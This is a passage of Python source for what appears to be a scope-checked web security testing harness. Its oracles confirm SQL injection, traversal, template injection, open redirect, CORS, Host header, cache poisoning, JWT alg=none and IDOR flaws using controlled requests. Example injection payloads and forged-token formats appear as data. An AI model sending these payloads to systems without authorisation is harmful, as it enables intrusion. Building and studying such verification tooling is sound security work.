"""Oracles: the only thing that can turn a hypothesis into a finding.

Design rule: collect() touches the world, decide() is a pure function of what was collected.
That single split gives us three things for one cost - deterministic verdicts, offline replay
(decide on the recorded evidence), and a testable acceptance predicate.

Grades: A deterministic, B strong with controls, C corroborating only.
Status: proven | refuted | unprovable | inconclusive.
"""

from __future__ import annotations

import base64
import html.parser
import ipaddress
import json
import os
import re
import shutil
import signal
import socket
import struct
import subprocess
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import asdict, dataclass, field
from xml.dom import minidom

from .util import canon, rand_hex, read_jsonl, sha256, truncate


@dataclass
class Verdict:
    status: str
    grade: str
    reason: str
    evidence: dict = field(default_factory=dict)
    artifacts: list[str] = field(default_factory=list)
    finding_key: str = ""

    def as_dict(self) -> dict:
        return asdict(self)


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *_a, **_k):
        return None


def http(
    url: str,
    method: str = "GET",
    headers: dict | None = None,
    body: str | bytes | None = None,
    timeout: float = 10.0,
    follow: bool = True,
) -> dict:
    headers = dict(headers or {})
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method.upper())
    for k, v in headers.items():
        req.add_header(k, v)
    opener = urllib.request.build_opener() if follow else urllib.request.build_opener(_NoRedirect)
    started = time.time()
    try:
        with opener.open(req, timeout=timeout) as resp:
            raw = resp.read()
            status, hdrs = resp.status, dict(resp.headers)
    except urllib.error.HTTPError as e:
        try:
            raw = e.read()
        finally:
            e.close()
        status, hdrs = e.code, dict(e.headers or {})
    except Exception as e:  # connection refused, TLS, DNS...
        return {
            "url": url,
            "method": method.upper(),
            "status": 0,
            "error": f"{type(e).__name__}: {e}",
            "headers": {},
            "body": "",
            "elapsed_ms": int((time.time() - started) * 1000),
        }
    text = raw.decode(errors="replace")
    view = truncate(text)
    return {
        "url": url,
        "method": method.upper(),
        "request_headers": headers,
        "status": status,
        "headers": {k.lower(): v for k, v in hdrs.items()},
        "body": view if view else text,
        "body_len": len(text),
        "body_sha": __import__("hashlib").sha256(raw).hexdigest()[:16],
        "elapsed_ms": int((time.time() - started) * 1000),
    }


class Ctx:
    """Everything an oracle may touch. Scope is checked before every request."""

    def __init__(self, scope, evidence, canary=None, timeout: float = 10.0):
        self.scope = scope
        self.evidence = evidence
        self.canary = canary
        self.timeout = timeout

    def ident(self, label: str | None) -> dict:
        if not label:
            return {}
        try:
            return self.scope.identity_headers(label)
        except Exception as e:
            raise ValueError(
                f"unknown identity {label!r}; known identities: {sorted(self.scope.identities)}; "
                "pass literal headers_a/headers_b instead"
            ) from e

    UA = "hx-harness/0.1"

    def fetch(self, url, method="GET", headers=None, body=None, identity=None, follow=True) -> dict:
        decision = self.scope.resolve_url(url, method)
        self.evidence.emit("scope.decision", action={"primitive": "http", "url": url}, **{"decision": decision.as_event()})
        if not decision.allow:
            raise PermissionError(f"scope denied: {decision.rule} for {decision.target}")
        hdrs = {"User-Agent": self.UA, **self.ident(identity), **(headers or {})}
        res = http(url, method, hdrs, body, timeout=self.timeout, follow=follow)
        if len(res.get("body", "")) > 4000:
            aid = self.evidence.artifact(res["body"], "http.body")
            res["body"] = f"[artifact {aid}]\n" + res["body"][:1200]
            res["body_artifact"] = aid
        return res

    def validate_browser(self, url: str) -> None:
        decision = self.scope.resolve_url(url)
        self.evidence.emit(
            "scope.decision", action={"primitive": "browser", "url": url},
            **{"decision": decision.as_event()},
        )
        if not decision.allow:
            raise PermissionError(f"scope denied: {decision.rule} for {decision.target}")

    def browser(self, url: str, timeout: float = 30.0) -> tuple[str | None, str, list[dict]]:
        self.validate_browser(url)
        return _browser_dom(url, timeout=timeout, scope=self.scope, evidence=self.evidence)

    def canary_hits(self, since: float | None = None) -> list[dict]:
        if not self.canary:
            return []
        return [h for h in self.canary.hits if since is None or h["ts"] >= since]

    def resolve_identity(self, p: dict, which: str) -> dict | None:
        """Literal headers win over an identity label: explicit beats named."""
        raw = p.get(f"headers_{which}")
        if not raw:
            label = p.get(f"identity_{which}")
            return self.ident(label) if label else None
        if isinstance(raw, dict):
            return raw
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            pass
        text = str(raw).strip()
        if "=" in text and not text.lower().startswith(("cookie:", "authorization:")):
            return {"Cookie": text}  # bare cookie value: sid=alice
        name, _, value = text.partition(":")
        if name and value:
            return {name.strip(): value.strip()}  # "Cookie: sid=alice"
        return {"Cookie": text}


def combine(verdicts: list[Verdict]) -> Verdict:
    """One rule for repeated attempts, shared by run() and replay()."""
    if not verdicts:
        return Verdict("unprovable", "C", "no attempts recorded", {})
    statuses = [v.status for v in verdicts]
    if statuses[0] != "refuted":
        return verdicts[0]
    if any(s != "refuted" for s in statuses):
        return Verdict(
            "inconclusive",
            "B",
            f"refutation did not repeat across {len(statuses)} attempts ({', '.join(statuses)}): "
            "the target is unstable, so this is not evidence of absence",
            verdicts[0].evidence,
        )
    first = verdicts[0]
    return Verdict("refuted", first.grade, f"{first.reason} (stable {len(statuses)}/{len(statuses)} attempts)",
                   first.evidence, list(first.artifacts), first.finding_key)


def _collapse_diff(path: str, own: str) -> str:
    """`/profile/bob` + `/profile/alice` is one bug on `/profile/{id}`, not two findings."""
    if not path or not own:
        return path
    a, b = path.strip("/").split("/"), own.strip("/").split("/")
    if len(a) != len(b):
        return path
    diff = [i for i, (x, y) in enumerate(zip(a, b)) if x != y]
    if len(diff) != 1:
        return path
    a[diff[0]] = "{id}"
    return "/" + "/".join(a)


class Oracle:
    name = "base"
    grade = "C"
    doc = ""
    requires: tuple[str, ...] = ()
    optional: tuple[str, ...] = ()

    def collect(self, ctx: Ctx, p: dict) -> dict:
        raise NotImplementedError

    def decide(self, ev: dict) -> Verdict:
        raise NotImplementedError

    def finding_key(self, p: dict) -> str:
        """One bug, one key: class + host + path template. Two proofs of the same flaw collapse."""
        from urllib.parse import urlsplit

        from .surface import template_path

        base = p.get("base") or ""
        path = p.get("path_other") or p.get("path") or ""
        if not base and p.get("url_template"):
            probe = p["url_template"].replace("{canary}", "").replace("{nonce}", "")
            try:
                u = urlsplit(probe)
                base, path = f"{u.scheme}://{u.netloc}", u.path
            except ValueError:
                base = ""
        if base:
            u = urlsplit(base)
            return f"{self.name.split('.')[0]}|{u.hostname}:{u.port or 80}|{template_path(_collapse_diff(path, p.get('path_own') or ''))}"
        if p.get("rule_file"):
            try:
                with open(p["rule_file"], "rb") as f:
                    return f"detection|{__import__('hashlib').sha256(f.read()).hexdigest()[:12]}"
            except OSError:
                return ""
        return ""

    def run(self, ctx: Ctx, p: dict, stability: int = 3) -> tuple[dict, Verdict]:
        missing = [k for k in self.requires if not p.get(k)]
        if missing:
            raise ValueError(f"{self.name}: missing params {missing}")
        attempts: list[dict] = []
        for _ in range(max(1, stability)):
            attempts.append(self.collect(ctx, p))
            if self.decide(attempts[-1]).status != "refuted":
                break  # only negatives need repeating
        verdict = combine([self.decide(a) for a in attempts])
        ev = attempts[0] if len(attempts) == 1 else {"attempts": attempts}
        verdict.finding_key = self.finding_key(p)
        aid = ctx.evidence.artifact(json.dumps(ev, indent=2, default=str), f"oracle.{self.name}.evidence")
        verdict.artifacts.append(aid)
        ctx.evidence.emit(
            "oracle.result",
            oracle=self.name,
            status=verdict.status,
            grade=verdict.grade,
            reason=verdict.reason,
            params={k: v for k, v in p.items() if "secret" not in k and "headers" not in k},
            artifacts=verdict.artifacts,
            evidence_artifact=aid,
            finding_key=verdict.finding_key,
            stability=len(attempts),
        )
        return ev, verdict


# --------------------------------------------------------------------------- http.diff


# Status, body and the headers a security boundary actually shows up in. Everything else
# (Date, Server, X-Request-Id) differs between any two responses and proves nothing.
DIFF_HEADERS = (
    "location",
    "access-control-allow-origin",
    "access-control-allow-credentials",
)


def _diff_sig(res: dict) -> tuple:
    hdrs = tuple(sorted((h, res.get("headers", {}).get(h, "")) for h in DIFF_HEADERS))
    return (res["status"], res["body_sha"], hdrs)


def _as_headers(value) -> dict:
    """Accept a JSON object, 'Name: value', or a bare cookie string for header params."""
    if isinstance(value, dict):
        return value
    if not value:
        return {}
    text = str(value).strip()
    if not text:
        return {}
    try:
        parsed = json.loads(text)
        if isinstance(parsed, dict):
            return parsed
    except json.JSONDecodeError:
        pass
    name, sep, val = text.partition(":")
    if sep and name.strip() and " " not in name.strip() and not name.strip().startswith(("http", "https")):
        return {name.strip(): val.strip()}
    if "=" in text:
        return {"Cookie": text}
    return {}


def _url_value(value) -> str:
    """Encode raw SQLi/SSTI payloads; leave pre-encoded values and URLs alone."""
    text = str(value)
    if "%" in text:
        return text
    if any(ch in text for ch in " \"'<>{}"):
        return urllib.parse.quote(text, safe="")
    return text


class HttpDiff(Oracle):
    name = "http.diff"
    grade = "B"
    doc = "Same request shape, two inputs; a stable difference across repeats is the signal. Corroborate per class."
    requires = ("url_template",)
    optional = (
        "value",
        "benign",
        "method",
        "body",
        "repeats",
        "identity_a",
        "headers_a",
        "headers_test",
        "headers_control",
        "follow",
    )

    def collect(self, ctx: Ctx, p: dict) -> dict:
        nonce = p.get("nonce") or rand_hex(6)
        url = p["url_template"].replace("{nonce}", nonce).replace("{value}", _url_value(p.get("value", nonce)))
        benign_url = p["url_template"].replace("{nonce}", nonce).replace(
            "{value}", _url_value(p.get("benign", "hx-benign-" + nonce))
        )
        baseline_value = p.get("baseline")
        baseline_url = p["url_template"].replace("{nonce}", nonce).replace(
            "{value}", _url_value(baseline_value if baseline_value is not None else nonce)
        )
        repeats = int(p.get("repeats", 3))
        if repeats < 1:
            raise ValueError("repeats must be at least 1")
        ident = ctx.resolve_identity(p, "a") or {}
        # Header-varying classes (CORS, host header, cache poisoning) need the probe to differ by
        # header rather than by URL value; without this they are unprovable and look clean.
        t_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_test")).items()}}
        c_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_control")).items()}}
        # Redirect-target classes must not be followed: the Location header is the evidence, and
        # chasing it turns a provable finding into a transport failure.
        follow = bool(p.get("follow", True))
        test = [ctx.fetch(url, p.get("method", "GET"), t_hdrs, p.get("body"), follow=follow) for _ in range(repeats)]
        ctrl = [ctx.fetch(benign_url, p.get("method", "GET"), c_hdrs, p.get("body"), follow=follow) for _ in range(repeats)]
        baseline = [
            ctx.fetch(baseline_url, p.get("method", "GET"), c_hdrs, p.get("body"), follow=follow)
            for _ in range(repeats)
        ] if baseline_value is not None else []
        return {
            "nonce": nonce,
            "test_url": url,
            "benign_url": benign_url,
            "baseline_url": baseline_url,
            "test": test,
            "control": ctrl,
            "baseline": baseline,
        }

    def decide(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control"))
        if problem:
            return problem
        if _diff_sig(arms["test"]) == _diff_sig(arms["control"]):
            return Verdict("refuted", "B", "test and benign inputs are indistinguishable", ev)
        return Verdict("proven", "B", "stable differential response; needs class-specific corroboration", ev)


def _stable_arms(ev: dict, names: tuple[str, ...]) -> tuple[dict | None, Verdict | None]:
    """Return one stable response per arm, or the verdict that explains why none is usable."""
    first = {}
    for name in names:
        rows = ev.get(name) or []
        if not rows:
            return None, Verdict("unprovable", "C", f"no {name} responses recorded", ev)
        if any(r["status"] == 0 for r in rows):
            return None, Verdict("unprovable", "C", f"transport failure in {name} arm; not evidence of anything", ev)
        if len({_diff_sig(r) for r in rows}) > 1:
            return None, Verdict("inconclusive", "C", f"non-deterministic responses across {name} repeats", ev)
        first[name] = rows[0]
    return first, None


def _request_header(res: dict, name: str) -> str:
    return next(
        (str(v) for k, v in res.get("request_headers", {}).items() if k.lower() == name.lower()),
        "",
    )


def _jwt_refused(res: dict, marker: str) -> bool:
    if marker in res.get("body", ""):
        return False
    if res["status"] in (401, 403):
        return True
    return res["status"] in (301, 302, 303, 307, 308) and bool(res.get("headers", {}).get("location"))


def _link_with_host(body: str, host: str, marker: str) -> bool:
    for candidate in re.findall(r"(?:https?:)?//[^\s<>\"']+", body):
        try:
            parts = urllib.parse.urlsplit(candidate)
        except ValueError:
            continue
        if parts.netloc.lower() == host.lower() and marker in candidate:
            return True
    return False


# --------------------------------------------------------------------------- class-specific HTTP proofs


def _sql_predicate_shape(payload: str) -> bool:
    if not re.search(r"\b(?:AND|OR)\b", payload, re.I):
        return False
    quoted_predicate = re.search(
        r"(['\"])(?:\\.|(?!\1).)*\1\s*(?:<=|>=|!=|<>|=|<|>)\s*(['\"])(?:\\.|(?!\2).)*\2",
        payload, re.S,
    )
    return bool(
        quoted_predicate
        or re.search(r"\b\d+\s*(?:<=|>=|!=|<>|=|<|>)\s*\d+\b", payload)
        or re.search(r"\b(?:AND|OR)\s+(?:\d+|true|false)\b", payload, re.I)
    )


CLASSPROOF_REQUIRES = {
    "sqli": ("value", "benign", "baseline", "marker"),
    "traversal": ("value", "benign", "baseline", "marker"),
    "ssti": ("value", "benign", "expect", "benign_expect"),
    "redirect": ("value", "benign", "baseline"),
    "cors": ("marker", "headers_test", "headers_control"),
    "host": ("marker", "headers_test", "headers_control"),
    "cache": ("marker", "headers_test"),
    "jwt": ("marker", "headers_test", "headers_control"),
}
CLASSPROOF_VALUES = (
    "value", "benign", "baseline", "marker", "expect", "benign_expect", "expect_alg", "control_url",
)


class ClassProof(HttpDiff):
    """One collector, eight acceptance predicates; generic differences remain http.diff."""

    name = "http.classproof"
    grade = "A"
    doc = (
        "Class-specific proof for sqli, traversal, ssti, redirect, cors, host, cache or jwt. "
        "Grade A requires the named predicate and every control; a mere response difference is not enough."
    )
    requires = ("url_template", "class")
    optional = HttpDiff.optional + (
        "baseline", "marker", "expect", "benign_expect", "expect_alg", "control_url",
    )

    def collect(self, ctx: Ctx, p: dict) -> dict:
        kind = str(p.get("class", "")).lower()
        if kind not in CLASSPROOF_REQUIRES:
            raise ValueError(f"unknown class {kind!r}; choose from {', '.join(sorted(CLASSPROOF_REQUIRES))}")
        missing = [k for k in CLASSPROOF_REQUIRES[kind] if not p.get(k)]
        if missing:
            raise ValueError(f"class={kind} proof needs params {missing}")
        if kind == "cache":
            ev = self._collect_cache(ctx, p)
        elif kind == "jwt":
            ev = self._collect_jwt(ctx, p)
        else:
            if kind == "redirect":
                p = {**p, "follow": False}
            ev = super().collect(ctx, p)
        ev["kind"] = kind
        ev["values"] = {k: p.get(k) for k in CLASSPROOF_VALUES if k in p}
        return ev

    def _collect_cache(self, ctx: Ctx, p: dict) -> dict:
        """Clean control on a fresh URL, attacker prime, then a victim read of the same URL."""
        nonce = p.get("nonce") or rand_hex(6)
        url = p["url_template"].replace("{nonce}", nonce).replace("{value}", _url_value(p.get("value", nonce)))
        if "hx_prime=" not in url:
            url += ("&" if "?" in url else "?") + f"hx_prime={nonce}"
        clean_url = str(
            p.get("control_url") or f"{url}{'&' if '?' in url else '?'}hx_clean={nonce}"
        ).replace("{nonce}", nonce).replace("{value}", _url_value(p.get("value", nonce)))
        ident = ctx.resolve_identity(p, "a") or {}
        t_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_test")).items()}}
        c_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_control")).items()}}
        method = p.get("method", "GET")
        follow = bool(p.get("follow", True))
        repeats = int(p.get("repeats", 3))
        if repeats < 1:
            raise ValueError("repeats must be at least 1")
        clean = ctx.fetch(clean_url, method, c_hdrs, p.get("body"), follow=follow)
        attack = ctx.fetch(url, method, t_hdrs, p.get("body"), follow=follow)
        victims = [ctx.fetch(url, method, c_hdrs, p.get("body"), follow=follow) for _ in range(repeats)]
        return {
            "nonce": nonce,
            "test_url": url,
            "benign_url": clean_url,
            "baseline_url": clean_url,
            "baseline": [clean],
            "test": [attack],
            "control": victims,
        }

    def _collect_jwt(self, ctx: Ctx, p: dict) -> dict:
        """Candidate and garbage share identity headers; the anonymous control has none."""
        nonce = p.get("nonce") or rand_hex(6)
        url = p["url_template"].replace("{nonce}", nonce).replace("{value}", str(p.get("value", nonce)))
        repeats = int(p.get("repeats", 3))
        if repeats < 1:
            raise ValueError("repeats must be at least 1")
        ident = ctx.resolve_identity(p, "a") or {}
        t_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_test")).items()}}
        c_hdrs = {**ident, **{k: str(v).replace("{nonce}", nonce) for k, v in _as_headers(p.get("headers_control")).items()}}
        method = p.get("method", "GET")
        follow = False  # a login redirect is a refusal, not a successful protected response
        test = [ctx.fetch(url, method, t_hdrs, p.get("body"), follow=follow) for _ in range(repeats)]
        control = [ctx.fetch(url, method, c_hdrs, p.get("body"), follow=follow) for _ in range(repeats)]
        anonymous = [ctx.fetch(url, method, {}, p.get("body"), follow=follow) for _ in range(repeats)]
        return {
            "nonce": nonce,
            "test_url": url,
            "benign_url": url,
            "baseline_url": url,
            "test": test,
            "control": control,
            "baseline": anonymous,
        }

    def finding_key(self, p: dict) -> str:
        key = super().finding_key(p)
        kind = str(p.get("class", "")).lower()
        if kind and key.startswith("http|"):
            return f"{kind}|{key.split('|', 1)[1]}"
        return key

    def decide(self, ev: dict) -> Verdict:
        deciders = {
            "sqli": self._decide_sqli,
            "traversal": self._decide_traversal,
            "ssti": self._decide_ssti,
            "redirect": self._decide_redirect,
            "cors": self._decide_cors,
            "host": self._decide_host,
            "cache": self._decide_cache,
            "jwt": self._decide_jwt,
        }
        kind = ev.get("kind", "")
        if kind not in deciders:
            return Verdict("unprovable", "C", f"unknown class proof {kind!r}", ev)
        return deciders[kind](ev)

    def _decide_sqli(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control", "baseline"))
        if problem:
            return problem
        values = ev["values"]
        payloads = [urllib.parse.unquote(str(values[k])) for k in ("value", "benign", "baseline")]
        if not all(_sql_predicate_shape(payload) for payload in payloads):
            return Verdict(
                "unprovable", "C",
                "sqli proof needs true, false and absent-row boolean predicate payloads; use "
                "value=\"alice' AND '1'='1'\" benign=\"alice' AND '1'='2'\" "
                "baseline=\"zzz' AND '1'='1'\" marker=alice (the final predicate quote matters; "
                "raw values are URL-encoded automatically)",
                ev,
            )
        if any(arms[name]["status"] != 200 for name in arms):
            return Verdict("unprovable", "C", "boolean sqli arms must all complete with HTTP 200", ev)
        marker = str(values["marker"])
        test, control, baseline = (arms[name] for name in ("test", "control", "baseline"))
        if (
            marker in test.get("body", "")
            and marker not in control.get("body", "")
            and marker not in baseline.get("body", "")
            and test["body_sha"] != control["body_sha"]
        ):
            return Verdict(
                "proven", "A",
                f"true predicate returned {marker!r}; false predicate and true predicate on an absent row did not",
                ev,
            )
        return Verdict(
            "refuted", "B",
            f"boolean predicate semantics were not observed; marker {marker!r} must be returned only by the "
            "true-predicate arm",
            ev,
        )

    def _decide_traversal(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control", "baseline"))
        if problem:
            return problem
        values = ev["values"]
        marker = str(values["marker"])
        paths = {k: urllib.parse.unquote(str(values[k])) for k in ("value", "benign", "baseline")}
        attack_path, missing_path, public_path = paths["value"], paths["benign"], paths["baseline"]
        if ".." not in attack_path or ".." not in missing_path or ".." in public_path:
            return Verdict("unprovable", "C", "traversal proof needs outside-root attack/missing paths and an in-root control", ev)
        if any(marker in path for path in paths.values()):
            return Verdict("unprovable", "C", "traversal marker must be absent from every input path", ev)
        test, control, baseline = (arms[name] for name in ("test", "control", "baseline"))
        if (
            test["status"] == 200
            and marker in test.get("body", "")
            and control["body_sha"] != test["body_sha"]
            and marker not in control.get("body", "")
            and baseline["status"] == 200
            and marker not in baseline.get("body", "")
            and test["body_sha"] != baseline["body_sha"]
        ):
            return Verdict(
                "proven", "A",
                f"outside-root marker {marker!r} returned; missing-file and public-file controls did not contain it",
                ev,
            )
        return Verdict("refuted", "B", "outside-root marker was not isolated from the controls", ev)

    def _decide_ssti(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control"))
        if problem:
            return problem
        values = ev["values"]
        expected = str(values["expect"])
        control_expected = str(values["benign_expect"])
        if (
            expected == control_expected
            or expected in str(values["value"])
            or control_expected in str(values["benign"])
        ):
            return Verdict(
                "unprovable", "C",
                "ssti expected outputs must be distinct and absent from the input expressions; use "
                "value={{7*7}}, benign={{7*8}}, expect=49, benign_expect=56 (URL-encode in URLs)",
                ev,
            )
        test, control = arms["test"], arms["control"]
        test_body, control_body = test.get("body", ""), control.get("body", "")
        if (
            test["status"] == 200
            and control["status"] == 200
            and expected in test_body
            and control_expected not in test_body
            and control_expected in control_body
            and expected not in control_body
            and test["body_sha"] != control["body_sha"]
        ):
            return Verdict(
                "proven", "A",
                f"two expressions produced their distinct expected outputs {expected!r} and {control_expected!r}",
                ev,
            )
        return Verdict(
            "refuted", "B",
            "expressions did not produce the expected evaluated outputs; check expect/benign_expect match "
            "value={{7*7}} -> 49 and benign={{7*8}} -> 56",
            ev,
        )

    def _decide_redirect(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control", "baseline"))
        if problem:
            return problem
        values = ev["values"]
        external = [str(values["value"]), str(values["baseline"])]
        internal = str(values["benign"])
        external_parts = [urllib.parse.urlsplit(url) for url in external]
        if any(part.scheme not in ("http", "https") or not part.netloc for part in external_parts):
            return Verdict("unprovable", "C", "redirect proof needs two absolute external destinations", ev)
        target = urllib.parse.urlsplit(str(ev.get("test_url") or ""))
        target_origin = (target.scheme.lower(), target.netloc.lower())
        if any((part.scheme.lower(), part.netloc.lower()) == target_origin for part in external_parts):
            return Verdict("unprovable", "C", "redirect destinations must differ from the target origin", ev)
        if not internal.startswith("/") or internal.startswith("//"):
            return Verdict("unprovable", "C", "redirect control must be an on-origin absolute path", ev)
        expected = {"test": external[0], "control": internal, "baseline": external[1]}
        for name, res in arms.items():
            if res["status"] not in (301, 302, 303, 307, 308):
                return Verdict("refuted", "B", f"{name} arm returned {res['status']}, not a redirect", ev)
            if res.get("headers", {}).get("location") != expected[name]:
                return Verdict("refuted", "B", f"{name} arm did not preserve its supplied destination", ev)
        if external[0] == external[1]:
            return Verdict("unprovable", "C", "redirect destinations must be distinct", ev)
        return Verdict("proven", "A", "two arbitrary off-origin destinations accepted while the on-origin control stayed local", ev)

    def _decide_cors(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control"))
        if problem:
            return problem
        marker = str(ev["values"]["marker"])
        origins = [_request_header(arms[name], "origin") for name in ("test", "control")]
        if not all(origins) or origins[0] == origins[1]:
            return Verdict("unprovable", "C", "cors proof needs two distinct Origin headers", ev)
        for name, origin in zip(("test", "control"), origins):
            res = arms[name]
            headers = res.get("headers", {})
            if (
                res["status"] != 200
                or headers.get("access-control-allow-origin") != origin
                or headers.get("access-control-allow-credentials", "").lower() != "true"
                or marker not in res.get("body", "")
            ):
                preview = (res.get("body") or "").replace("\n", " ")[:120]
                return Verdict(
                    "refuted", "B",
                    f"{name} origin was not reflected with credentials and marker {marker!r}; marker must be "
                    f"a field present in the response body (body: {preview!r})",
                    ev,
                )
        return Verdict("proven", "A", "two distinct origins received exact ACAO reflection, credentials and the protected marker", ev)

    def _decide_host(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control"))
        if problem:
            return problem
        marker = str(ev["values"]["marker"])
        hosts = [_request_header(arms[name], "host") for name in ("test", "control")]
        if not all(hosts) or hosts[0] == hosts[1]:
            return Verdict("unprovable", "C", "host proof needs two distinct Host headers", ev)
        for name, host in zip(("test", "control"), hosts):
            res = arms[name]
            body = res.get("body", "") + "\n" + res.get("headers", {}).get("location", "")
            if res["status"] != 200 or not _link_with_host(body, host, marker):
                return Verdict(
                    "refuted", "B",
                    f"{name} Host did not control the security-sensitive link; marker {marker!r} must be a "
                    "path/token present in a link in both arms (for reset links use marker=/reset?token=), "
                    "not the attacker host itself",
                    ev,
                )
        return Verdict("proven", "A", "the supplied Host value controlled a token-bearing link in both request arms", ev)

    def _decide_cache(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("baseline", "test"))
        if problem:
            return problem
        clean, attack = arms["baseline"], arms["test"]
        victims = ev.get("control") or []
        if not victims:
            return Verdict("unprovable", "C", "no victim responses recorded", ev)
        if any(res["status"] != 200 for res in (clean, attack, *victims)):
            return Verdict("unprovable", "C", "cache clean, prime and victim arms must all complete with HTTP 200", ev)
        marker = str(ev["values"]["marker"])
        if marker in clean.get("body", ""):
            return Verdict("inconclusive", "C", "the fresh control already contained the attacker marker", ev)
        if marker not in attack.get("body", ""):
            return Verdict(
                "refuted", "B",
                f"the attacker marker {marker!r} was not accepted on the prime request; marker should equal "
                "the injected X-Forwarded-Host value (for example hx.invalid)",
                ev,
            )
        crossed = [marker in res.get("body", "") for res in victims]
        if not all(crossed):
            return Verdict(
                "refuted", "B",
                f"the poisoned marker crossed on only {sum(crossed)}/{len(crossed)} victim reads",
                ev,
            )
        identical = sum(res["body_sha"] == attack["body_sha"] for res in victims)
        return Verdict(
            "proven", "A",
            f"attacker marker crossed on {len(victims)}/{len(victims)} victim reads ({identical} byte-identical)",
            ev,
        )

    def _decide_jwt(self, ev: dict) -> Verdict:
        arms, problem = _stable_arms(ev, ("test", "control", "baseline"))
        if problem:
            return problem
        test, control, anonymous = (arms[name] for name in ("test", "control", "baseline"))
        authorization = _request_header(test, "authorization")
        token = authorization[7:].strip() if authorization.lower().startswith("bearer ") else ""
        parts = token.split(".")
        if len(parts) != 3:
            return Verdict("unprovable", "C", "jwt proof needs a three-part Bearer token in headers_test", ev)
        try:
            header = json.loads(base64.urlsafe_b64decode(parts[0] + "==="))
        except Exception:
            return Verdict("unprovable", "C", "jwt header is not valid base64url JSON", ev)
        expected_alg = str(ev["values"].get("expect_alg", "none"))
        if header.get("alg") != expected_alg:
            return Verdict("unprovable", "C", f"jwt proof expected alg={expected_alg!r}, got {header.get('alg')!r}", ev)
        marker = str(ev["values"]["marker"])
        if (
            test["status"] == 200
            and marker in test.get("body", "")
            and _jwt_refused(control, marker)
            and _jwt_refused(anonymous, marker)
        ):
            return Verdict(
                "proven", "A",
                f"alg={expected_alg} reached the protected marker; garbage and anonymous controls were refused",
                ev,
            )
        return Verdict(
            "refuted", "B",
            "the candidate token did not bypass the protected endpoint; headers_test needs a three-part "
            "alg=none JWT and marker must be a string in the protected response",
            ev,
        )


# --------------------------------------------------------------------------- IDOR


class IdorDifferential(Oracle):
    name = "idor.differential"
    grade = "A"
    doc = (
        "A's identity on B's object returns B's sealed nonce; own, owner, anonymous and missing-object "
        "controls must agree. Optional JSON bodies support REST and GraphQL endpoints."
    )
    requires = ("base", "path_other")
    optional = (
        "path_own", "path_missing", "method", "nonce_field", "identity_a", "headers_a", "identity_b", "headers_b",
        "body_other", "body_own", "body_missing", "nonce_path",
    )

    def finding_key(self, p: dict) -> str:
        key = super().finding_key(p)
        if p.get("body_other") is not None:
            nonce_path = p.get("nonce_path") or p.get("nonce_field") or ""
            endpoint = p["path_other"].rstrip("/").rsplit("/", 1)[-1]
            operation = ".".join(nonce_path.split(".")[:-1]) or endpoint
            key += "#" + operation
        return key

    def collect(self, ctx: Ctx, p: dict) -> dict:
        base = p["base"].rstrip("/")
        body_mode = p.get("body_other") is not None
        if body_mode:
            missing = [k for k in ("body_own", "body_missing") if p.get(k) is None]
            if missing:
                raise ValueError(f"idor.differential body mode requires {', '.join(missing)}")
            if not (p.get("identity_b") or p.get("headers_b")):
                raise ValueError("idor.differential body mode requires identity_b or headers_b for owner control")
        nonce_path = p.get("nonce_path") or ""
        if nonce_path and not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)*", nonce_path):
            raise ValueError("nonce_path must be a dot-separated object field path")
        nonce_field = p.get("nonce_field") or ""
        if "." in nonce_field and not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)*", nonce_field):
            raise ValueError("nonce_field must be a flat name or a dot-separated object field path")
        path_own = p.get("path_own") or (p["path_other"] if body_mode else None)
        path_missing = p.get("path_missing") or (
            p["path_other"] if body_mode else p["path_other"].rstrip("/") + "-hxmissing" + rand_hex(3)
        )
        method = p.get("method", "POST" if body_mode else "GET")

        def headers(which):
            ident = (ctx.resolve_identity(p, which) or {}) if which else {}
            return {"Content-Type": "application/json", **ident} if body_mode else ident or None

        def body(name):
            value = p.get(name) if name else None
            return json.dumps(value) if isinstance(value, (dict, list)) else value

        def fetch(path, which, body_name=None):
            return ctx.fetch(base + path, method, headers(which), body(body_name), follow=False)

        other_body = "body_other" if body_mode else None
        a_other = fetch(p["path_other"], "a", other_body)
        a_missing = fetch(path_missing, "a", "body_missing" if body_mode else None)
        a_anon = fetch(p["path_other"], None, other_body)
        ex = {"a_other": a_other, "a_missing": a_missing, "a_anon": a_anon}
        if path_own:
            ex["a_own"] = fetch(path_own, "a", "body_own" if body_mode else None)
        if p.get("identity_b") or p.get("headers_b"):
            ex["b_other"] = fetch(p["path_other"], "b", other_body)
        params = {
            k: p.get(k)
            for k in (
                "base", "path_other", "nonce_field", "nonce_path", "body_other", "body_own", "body_missing",
            )
        }
        params.update(path_own=path_own, path_missing=path_missing, method=method)
        return {"exchanges": ex, "params": params}

    def decide(self, ev: dict) -> Verdict:
        ex = ev["exchanges"]
        field = ev["params"].get("nonce_path") or ev["params"].get("nonce_field") or "nonce"
        body_mode = ev["params"].get("body_other") is not None
        a_other, a_missing = ex["a_other"], ex["a_missing"]
        if a_other["status"] == 0 or a_missing["status"] == 0:
            return Verdict("unprovable", "C", "target unreachable", ev)
        if body_mode and any(response.get("body_artifact") for response in ex.values()):
            return Verdict(
                "unprovable", "C",
